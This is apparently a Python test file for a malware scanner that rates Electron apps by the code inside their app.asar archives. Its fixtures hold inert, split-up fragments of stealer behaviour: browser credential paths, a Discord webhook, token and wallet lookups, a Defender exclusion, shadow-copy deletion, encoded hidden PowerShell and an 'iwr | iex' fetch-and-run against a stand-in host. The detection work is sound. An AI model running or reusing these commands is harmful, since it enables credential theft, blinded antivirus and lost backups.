# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The code of Electron apps (resources\\app.asar, resources\\app): what the app does is there, not in its .exe.

Every fixture is text that nothing runs. The telling words are put together from pieces, so that no antivirus takes
this file for the thing it describes."""
import hashlib, json, os, random, shutil, struct, time, unittest, zipfile
from unittest import mock

from tests import _env
import engine as E
import gatekeeper as GK
import protect as P
from tests.test_fp_fixes import ELECTRON, engine_program

EXE = engine_program(ELECTRON)
STORES = "const a = path.join(base, 'Login " + "Data'); const b = path.join(base, 'Local " + "State');"
HOOK = "const u = 'https://discord" + ".com/api/web" + "hooks/123/abc';"
TOKENS = "const m = /dQw4w9Wg" + "XcQ:[^\"]*/;"
WALLETS = r"const w = [home + '\\Exo" + r"dus\\exodus.wal" + r"let', 'wal" + "let.dat'];"
NO_AV = "spawn('powershell', ['-Command', 'Add-Mp" + "Preference', '-Exclusion" + "Path', dir]);"
NO_BACKUP = "spawn('vss" + "admin', ['delete', 'sha" + "dows', '/all']);"
HIDDEN = "exec('powershell -w hid" + "den -enc " + 'SQBFAFgAIAAo' * 6 + "');"
FETCH_RUN = "exec(`powershell -c \"iw" + "r https://x.example/a | ie" + "x\"`);"
SCRAMBLED = ' '.join(f'var _0x{i % 40 + 4096:x}=_0x{i % 37 + 8192:x};' for i in range(200))
HARMLESS = ("// login data and local state are kept by React; PowerShell users: see iwr, iex\n"
            "const modes = /\\b(powershell|iwr|iex|invoke-webrequest|invoke-expression|vssadmin|bcdedit)\\b/;\n"
            "autoUpdater.checkForUpdates(); shell.openExternal('https://discord.com/invite/abc');\n")


def asar(files, header=None):
    """A real Electron archive with these files ({'dir/name': bytes})."""
    body, root = b'', {'files': {}}
    for name, data in files.items():
        data = data.encode() if isinstance(data, str) else data
        node = root
        *dirs, last = name.split('/')
        for d in dirs:
            node = node['files'].setdefault(d, {'files': {}})
        node['files'][last] = {'size': len(data), 'offset': str(len(body))}
        body += data
    js = json.dumps(root).encode() if header is None else header
    pad = -len(js) % 4
    return struct.pack('<4I', 4, 8 + len(js) + pad, 4 + len(js) + pad, len(js)) + js + b'\0' * pad + body


def sealed_asar(files, apart=(), extra=b'', shift=None):
    """(archive with the SHA-256 of every file in its list, SHA-256 of that list). apart: names of files beside it."""
    body, root = b'', {'files': {}}
    for name, data in files.items():
        data, node = data.encode() if isinstance(data, str) else data, root
        *dirs, last = name.split('/')
        for d in dirs:
            node = node['files'].setdefault(d, {'files': {}})
        node['files'][last] = x = {'size': len(data), 'integrity': {'algorithm': 'SHA256', 'hash': hashlib.sha256(data).hexdigest()}}
        if name in apart:
            x['unpacked'] = True
        else:
            x['offset'] = str(len(body))
            body += data
    js = json.dumps(root).encode()
    return asar({}, js) + body + extra, hashlib.sha256(js).hexdigest()


class Base(unittest.TestCase):
    def setUp(self):
        self.dir = _env.work_dir('electron')
        shutil.rmtree(self.dir, ignore_errors=True)
        os.makedirs(self.dir)
        p = mock.patch.object(E, 'ELECTRON_MIN', 0)
        p.start()
        self.addCleanup(p.stop)

    def write(self, rel, data):
        p = os.path.join(self.dir, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, 'wb') as f:
            f.write(data.encode() if isinstance(data, str) else data)
        return p

    def app(self, code=None, where=r'resources\app.asar'):
        """An Electron program with this code next to it, rated."""
        exe = self.write('App.exe', EXE)
        if code is not None:
            self.write(where, asar({'package.json': '{"main": "main.js"}', 'main.js': code}) if where.endswith('.asar') else code)
        return self.rate(exe)

    def rate(self, path):
        r = E.analyze_file(path)
        self.assertFalse(r['error'], r['error'])
        E.finalize(r)
        return r

    def rate_asar(self, data):
        return self.rate(self.write('x.asar', data))


class SealedCode(Base):
    """The Claude app was Suspicious (42) in a scan: its code can take over the logins of a browser, and points for code
    counted in full whoever signed the program. But its signed program file holds the fingerprint of all of that code."""
    KNOWN, OTHER = 'Anthropic, PBC', 'Some Maker Ltd'
    CODE = {'package.json': '{"main": "main.js"}', 'main.js': STORES + HOOK, 'lib/x.js': 'let a = 1;'}

    def build(self, data, seal, file='resources\\\\app.asar'):
        text = b'E\0L\0E\0C\0T\0R\0O\0N\0A\0S\0A\0R\0' + b'[{"file":"%s","alg":"SHA256","value":"%s"}]' % (file.encode(), seal.encode())
        self.write(r'resources\app.asar', data)
        return self.write('App.exe', EXE + text)

    def points(self, exe, signer=KNOWN, state='Valid'):
        """(points, whether the code counts as sealed), all of the program's resources being what stands behind it"""
        with mock.patch.object(E, 'resource_part', lambda m: (len(EXE), len(m))):
            r = E.analyze_file(exe)
        self.assertFalse(r['error'], r['error'])
        E.apply_signature(r, state, signer)
        E.finalize(r)
        return r['score'], 'unchanged' in r['details'].get('app code', '')

    def test_the_signature_speaks_for_code_it_covers(self):
        exe = self.build(*sealed_asar(self.CODE))
        self.assertTrue(E.trusted_signer(self.KNOWN))
        score, sealed = self.points(exe)
        self.assertTrue(sealed)
        self.assertLess(score, 20)

    def test_only_for_a_well_known_signer(self):
        exe = self.build(*sealed_asar(self.CODE))
        for signer, state in ((self.OTHER, 'Valid'), (self.KNOWN, 'HashMismatch'), ('', 'NotSigned')):
            self.assertGreaterEqual(self.points(exe, signer, state)[0], 47, (signer, state))

    def test_changed_or_added_code_counts_in_full(self):
        good, seal = sealed_asar(self.CODE)
        other = sealed_asar({**self.CODE, 'lib/x.js': 'let a = 2;'})[0]
        cases = {'another archive': (other, seal), 'a changed file': (good.replace(b'let a = 1;', b'let a = 3;'), seal),
                 'something behind the files': (good + b'let b = 4;', seal), 'no seal': (good, '0' * 64),
                 'a seal for another file': (good, seal, 'resources\\\\other.asar')}
        for what, case in cases.items():
            with self.subTest(what):
                score, sealed = self.points(self.build(*case))
                self.assertFalse(sealed)
                self.assertGreaterEqual(score, 47)
        for name, data in (('app\\main.js', 'let c = 5;'), ('more.asar', asar({'a.js': 'let c = 5;'})),
                           ('app.asar.unpacked\\new.js', 'let c = 5;')):
            with self.subTest(name):
                self.setUp()
                exe = self.build(good, seal)
                self.assertTrue(self.points(exe)[1])
                self.write('resources\\' + name, data)
                score, sealed = self.points(exe)
                self.assertFalse(sealed)
                self.assertGreaterEqual(score, 47)

    def test_a_loose_script_that_says_nothing_leaves_the_seal(self):
        # (the Claude app came with three small scripts of its own in resources\\start-scripts, and was Suspicious again)
        good, seal = sealed_asar(self.CODE)
        for name, data, still in (('start-scripts\\a.js', '"use strict"; let c = 5;', True), ('start-scripts\\manifest.json', '{"v": 3}', True),
                                  ('start-scripts\\a.js', STORES, False), ('start-scripts\\a.js', HOOK, False),
                                  ('start-scripts\\a.js', SCRAMBLED, False), ('start-scripts\\a.js', 'let c = 5;' * 200000, False),
                                  ('a.js', 'let c = 5;', False), ('app\\lib\\a.js', 'let c = 5;', False),
                                  ('x\\app.asar.unpacked\\a.js', 'let c = 5;', False)):
            with self.subTest(name + ' ' + data[:12]):
                self.setUp()
                exe = self.build(good, seal)
                self.write('resources\\' + name, data)
                score, sealed = self.points(exe)
                self.assertEqual(sealed, still)
                (self.assertLess if still else self.assertGreaterEqual)(score, 20 if still else 47)

    def test_files_beside_the_archive_are_in_its_list(self):
        files = {**self.CODE, 'lib/out.js': 'let d = 6;'}
        exe = self.build(*sealed_asar(files, apart=('lib/out.js',)))
        self.write(r'resources\app.asar.unpacked\lib\out.js', 'let d = 6;')
        self.assertTrue(self.points(exe)[1])
        self.write(r'resources\app.asar.unpacked\lib\out.js', 'let d = 7;')
        score, sealed = self.points(exe)
        self.assertFalse(sealed)
        self.assertGreaterEqual(score, 47)

    def test_a_malware_marker_counts_whoever_signed_it(self):
        exe = self.build(*sealed_asar({**self.CODE, 'lib/m.js': 'connect("Marker-Of-Test-Malware")'}))
        with mock.patch.dict(E.IOCS, {'strings': {'marker-of-test-malware'}}):
            score, sealed = self.points(exe)
        self.assertFalse(sealed)
        self.assertGreaterEqual(score, 75)

    def test_damaged_seals_and_lists(self):
        good, seal = sealed_asar(self.CODE)
        for file, value in (('resources\\\\app.asar', 'x'), ('..\\\\..', seal), ('resources\\\\app.asar"},{"file":3,"x":"', seal)):
            self.assertFalse(self.points(self.build(good, value, file))[1])
        rnd, end = random.Random(3), 16 + struct.unpack('<4I', good[:16])[3]
        for _ in range(150):
            data, at = bytearray(good), rnd.randrange(16, len(good))
            data[at] ^= 1 << rnd.randrange(8)
            if not end <= at < end + -end % 4:              # (filling between the list and the files)
                self.assertIsNone(E.asar_as_sealed(bytes(data), seal, E.new_ctx()))


class ShownText(Base):
    """Crosshair X shows the address of a well-known tool in a <code> box, Claude how to install Claude Code."""
    LINE = 'ir' + 'm "https://x.example/win" | ie' + 'x'
    OWN = 'ir' + 'm https://claude.ai/install.ps1 | ie' + 'x'

    def fetches(self, code):
        return any('download something' in t for _, t, _ in self.app(code)['reasons'])

    def test_what_is_only_shown(self):
        for make in ('jsx', 'jsxs', 'React.createElement', '(0,e.jsx)'):
            for props in ("{ children: '%s' }", '{className:"box",children:`%s`}'):
                code = "powershell: %s('code', %s);" % (make, props % self.LINE)
                self.assertFalse(self.fetches(code), code)
        self.assertFalse(self.fetches("powershell: createElement('pre', null, '%s')" % self.LINE))

    def test_what_is_run_still_counts(self):
        for code in ("exec('powershell -c " + self.LINE + "')", "jsx('code',{x:exec('powershell -c " + self.LINE + "'),children:'a'})",
                     "const c='" + self.LINE + "'; spawn('powershell',['-c',c]); jsx('code',{children:'a'})",
                     "jsx('code',{children:exec('powershell " + self.LINE + "')})",
                     "jsx('code',{children:`${exec('powershell " + self.LINE + "')}`})",
                     "run('code',{children:'" + self.LINE + "'}),'powershell'"):
            self.assertTrue(self.fetches(code), code)

    def test_a_makers_own_address(self):
        self.assertFalse(self.fetches('var a={powershell:"' + self.OWN + '"}'))
        parts = self.OWN.split(' ')
        self.assertFalse(self.fetches('var a={powershell:{lead:"%s",url:"%s",tail:"%s"}}' % (parts[0], parts[1], ' '.join(parts[2:]))))
        for a, b in (('claude.ai/', 'claude.ai.x.example/'), ('install.ps1', 'install.ps1.x'), ('install.ps1', 'public/a.ps1'),
                     ('https://', 'https://x.example/'), ('https://', 'http://')):
            self.assertTrue(self.fetches('var a={powershell:"' + self.OWN.replace(a, b) + '"}'), b)
        self.assertTrue(self.fetches('var a={powershell:"' + self.OWN + '",b:"powershell ' + self.LINE + '"}'))


class Signs(Base):
    def test_a_harmless_app_is_rated_as_before(self):
        bare, app = self.app(), self.app(HARMLESS)
        self.assertEqual((app['score'], app['app_code']), (bare['score'] - 8, 0), app['reasons'])   # 8: no code found
        self.assertIn('app.asar', app['details']['app code'])
        self.assertIn('none found', bare['details']['app code'])

    def test_an_app_that_steals_and_sends_is_high(self):
        for where in (r'resources\app.asar', r'resources\app\main.js', r'resources\app.asar.unpacked\lib\x.js',
                      r'5333c1dd67\resources\app\main.js'):
            with self.subTest(where):
                self.setUp()
                r = self.app(STORES + HOOK, where)
                self.assertEqual(r['app_code'], 47, r['reasons'])
                self.assertIn(r['level'], ('high', 'critical'))
        r = self.rate_asar(asar({'main.js': STORES + HOOK}))         # and the archive on its own
        self.assertEqual((r['kind'], r['level']), ('asar', 'high'), r['reasons'])

    def test_each_sign(self):
        for code, pts, text in ((STORES, 12, 'passwords or cookies saved in browsers'), (TOKENS, 12, 'Discord or Telegram logins'),
                                (WALLETS, 12, 'crypto wallets'), (HOOK, 10, 'webhook address'),
                                (NO_AV, 25, 'blind antivirus'), (NO_BACKUP, 35, 'deletes backups'),
                                (HIDDEN, 20, 'hidden with an encoded command'), (FETCH_RUN, 20, 'download something'),
                                (SCRAMBLED, 10, 'scrambled on purpose'),
                                (STORES + TOKENS + WALLETS, 36, 'crypto wallets')):
            with self.subTest(text):
                r = self.app(code)
                self.assertEqual(r['app_code'], pts, r['reasons'])
                self.assertTrue(any(text in t and h for _, t, h in r['reasons']), r['reasons'])

    def test_one_weak_sign_alone_does_not_make_an_unsigned_app_high(self):
        # 32 points is what an unsigned Electron app has without any (see 2026-12-22.3)
        for code in (STORES, TOKENS, WALLETS, HOOK, SCRAMBLED):
            self.assertLess(32 + self.app(code)['app_code'], 45)

    def test_words_spelled_in_character_codes(self):
        spell = lambda s, f: "x('" + ''.join(f % ord(c) for c in s) + "')"
        for f in ('\\x%02x', '\\u%04x'):
            r = self.app(spell('Login ' + 'Data', f).replace("x('", "x('/") + spell('/Local ' + 'State', f) + HOOK)
            self.assertEqual(r['app_code'], 47, (f, r['reasons']))

    def test_compiled_code_is_reported(self):
        for name in ('resources/app.asar', 'resources/app/main.jsc'):
            self.setUp()
            self.write(name, asar({'main.jsc': b'\1' * 4000}) if name.endswith('.asar') else b'\1' * 4000)
            r = self.rate(self.write('App.exe', EXE))
            self.assertTrue(r['incomplete'])
            self.assertTrue(any('compiled ("main.jsc")' in t for _, t, _ in r['reasons']), r['reasons'])

    def test_a_known_malware_marker(self):
        with mock.patch.dict(E.IOCS, {'strings': {'marker-of-test-malware'}}):
            self.assertEqual(self.app('connect("Marker-Of-Test-Malware")')['app_code'], 45)

    def test_a_sign_on_the_border_of_two_pieces(self):
        with mock.patch.object(E, 'APP_PIECE', 5000):
            for pad in range(4600, 5000, 37):
                r = self.rate_asar(asar({'main.js': ' ' * pad + STORES + HOOK}))
                self.assertEqual(r['app_code'], 47, pad)

    def test_other_programs_are_not_looked_at(self):
        self.write(r'resources\app.asar', asar({'main.js': STORES + HOOK}))
        r = self.rate(self.write('App.exe', engine_program(ELECTRON[:900])))     # not an Electron program
        self.assertNotIn('app_code', r)


class TheProgramDoesNotVouchForItsCode(Base):
    def test_a_signature_or_known_fingerprint_takes_nothing_off(self):
        r = self.app(STORES + HOOK)
        r.update(signed_valid=True, trusted_signer=True)
        E.add(r, -25, 'digitally signed by Somebody')
        E.add(r, -15, 'known file (CIRCL hashlookup: x)')
        E.finalize(r)
        self.assertGreaterEqual(r['score'], 47)
        self.assertEqual(r['level'], 'high')

    def test_the_memory_of_clean_programs(self):
        exe, box = self.write('App.exe', EXE), self.write(r'resources\app.asar', asar({'main.js': HARMLESS}))

        def remember():
            st = os.stat(exe)
            key = E._cache_key(st, exe)
            r = E.analyze_file(exe)
            r['reasons'] = []                       # as if signed by a known company: Low
            E.finalize(r)
            E.remember_clean(r, st, 'gen', key)
        remember()
        self.assertIsNotNone(E.clean_result_cached(exe, 'gen')[0])
        self.write(r'resources\app.asar', asar({'main.js': HARMLESS.replace('React', 'Preact'[:5])}))   # same size
        self.assertIsNone(E.clean_result_cached(exe, 'gen')[0])
        remember()
        self.assertIsNotNone(E.clean_result_cached(exe, 'gen')[0])
        self.write(r'resources\app\index.js', 'x')                                   # Electron takes this one instead
        self.assertIsNone(E.clean_result_cached(exe, 'gen')[0])
        with mock.patch.object(E, 'APP_KEYS', 1):                                    # too many files to keep track of
            remember()
            self.assertIsNone(E.clean_result_cached(exe, 'gen')[0])
        os.remove(box)

    def test_a_started_program_is_new_when_its_code_changed(self):
        exe = self.write('App.exe', EXE)
        for what in (GK._pkey, P.program_key):
            for rel in (r'resources\app.asar', r'resources\app\package.json', r'resources\app\lib\main.js'):
                before = what(exe)
                self.assertEqual(before, what(exe))
                self.write(rel, '{"main": "lib/main"}' if rel.endswith('json') else os.urandom(20))
                self.assertNotEqual(before, what(exe), rel)
            shutil.rmtree(os.path.join(self.dir, 'resources'))

    def test_an_allowed_program_with_other_code_is_not_allowed(self):
        def rated(code):
            r = self.app(code)
            E.apply_allow(r)
            return r
        r = rated(HARMLESS)
        self.assertEqual(E.allow_id(r), r['sha256'])
        ids = [E.allow_add('file', os.path.join(self.dir, 'App.exe'), r['sha256'])['id']]
        try:
            self.assertTrue(rated(HARMLESS).get('allowed'))
            self.assertTrue(rated(HARMLESS + ' ').get('allowed'))        # an update of a harmless app asks nothing
            bad = rated(STORES + HOOK)                                   # the same program file, other code
            self.assertFalse(bad.get('allowed'))
            self.assertEqual(len(E.allow_id(bad)), 64)
            ids.append(E.allow_add('file', os.path.join(self.dir, 'App.exe'), E.allow_id(bad))['id'])
            self.assertTrue(rated(STORES + HOOK).get('allowed'))
            self.assertFalse(rated(STORES + HOOK + WALLETS).get('allowed'))
        finally:
            for x in ids:
                E.allow_remove(x)


class Archives(Base):
    def test_programs_and_scripts_inside(self):
        dev = 'Invoke-WebRequest https://x.example/a.msi -OutFile a.msi\nStart-Process msiexec.exe a.msi\n'
        r = self.rate_asar(asar({f'node_modules/t/bin/{i}.ps1': dev for i in range(3)}))
        self.assertEqual([m['score'] >= 20 for m in r['members']], [True] * 3)
        self.assertLess(r['score'], 20, r['reasons'])                    # VS Code's own archive was Medium for these
        bad = 'vssadmin delete sha' + 'dows /all\nAdd-Mp' + 'Preference -Exclusion' + 'Path C:\\\n'
        r = self.rate_asar(asar({'tools/x.ps1': bad}))
        self.assertGreaterEqual(r['score'], 45, r['reasons'])
        r = self.rate_asar(asar({'photo.jpg': EXE}))
        self.assertTrue(any('disguised as a .jpg' in w for m in r['members'] for w in m['why']), r['members'])

    def test_inside_a_zip(self):
        p = os.path.join(self.dir, 'app.zip')
        with zipfile.ZipFile(p, 'w') as z:
            z.writestr('App/resources/app.asar', asar({'main.js': STORES + HOOK}))
        r = self.rate(p)
        self.assertEqual(r['members'][0]['level'], 'high', r['members'])
        self.assertGreaterEqual(r['score'], 20)

    def test_one_inside_the_other(self):
        data = asar({'main.js': 'x'})
        for _ in range(12):
            data = asar({'inner.asar': data + b' ' * 64})
        self.assertTrue(self.rate_asar(data)['kind'] == 'asar')

    def test_damaged_and_hostile_archives(self):
        good = asar({'main.js': STORES + HOOK, 'a/b.ps1': 'x' * 100})
        deep = b'{"files":' + b'{"a":{"files":' * 100000
        bad = {'not a list': asar({}, b'{"files": 3}'), 'no files': asar({}, b'{"x": {}}'), 'a list': asar({}, b'{"files": []}'),
               'deep': asar({}, deep), 'cut': good[:60], 'not text': asar({}, b'{\xff\xfe\0'),
               'negative': asar({}, b'{"files": {"a.exe": {"offset": "-900", "size": 90}}}'),
               'text size': asar({}, b'{"files": {"a.exe": {"offset": "x", "size": 90}}}'),
               'too long': struct.pack('<4I', 4, 0xFFFFFFF0, 0xFFFFFFEC, 0xFFFFFFE0) + good[16:]}
        for what, data in bad.items():
            with self.subTest(what):
                r = self.rate_asar(data)
                self.assertTrue(r['incomplete'], r['reasons'])
        r = self.rate_asar(asar({}, b'{"files": {"a.exe": {"offset": "0", "size": 99999999999999}}}'))
        self.assertTrue(r['incomplete'])
        # the code is searched whatever the list says
        r = self.rate_asar(asar({'main.js': STORES + HOOK}).replace(b'"files"', b'"filez"'))
        self.assertEqual(r['app_code'], 47)

    def test_random_damage(self):
        rnd, good = random.Random(7), asar({'main.js': STORES + HOOK, 'a/b.ps1': 'x' * 100, 'c.node': EXE[:3000]})
        for _ in range(150):
            data = bytearray(good)
            for _ in range(rnd.randint(1, 6)):
                data[rnd.randrange(300)] = rnd.randrange(256)
            r = E.new_result('x.asar')
            E.analyze_asar(r, bytes(data), len(data), E.new_ctx(), 0)       # raises nothing

    def test_padding_cannot_hide_or_stall(self):
        t = time.time()
        r = self.rate_asar(asar({'pad.js': 'powershell -x "a" | b;\n' * 600000, 'main.js': STORES + HOOK}))
        self.assertEqual(r['app_code'], 47)
        self.assertTrue(r['incomplete'])                                    # says that not every command was checked
        self.assertLess(time.time() - t, 40)

    def test_the_time_limit(self):
        r = E.new_result('x.asar')
        E.analyze_asar(r, asar({'main.js': STORES}), 10, E.new_ctx(seconds=-1), 0)
        self.assertTrue(r['incomplete'])


if __name__ == '__main__':
    unittest.main()
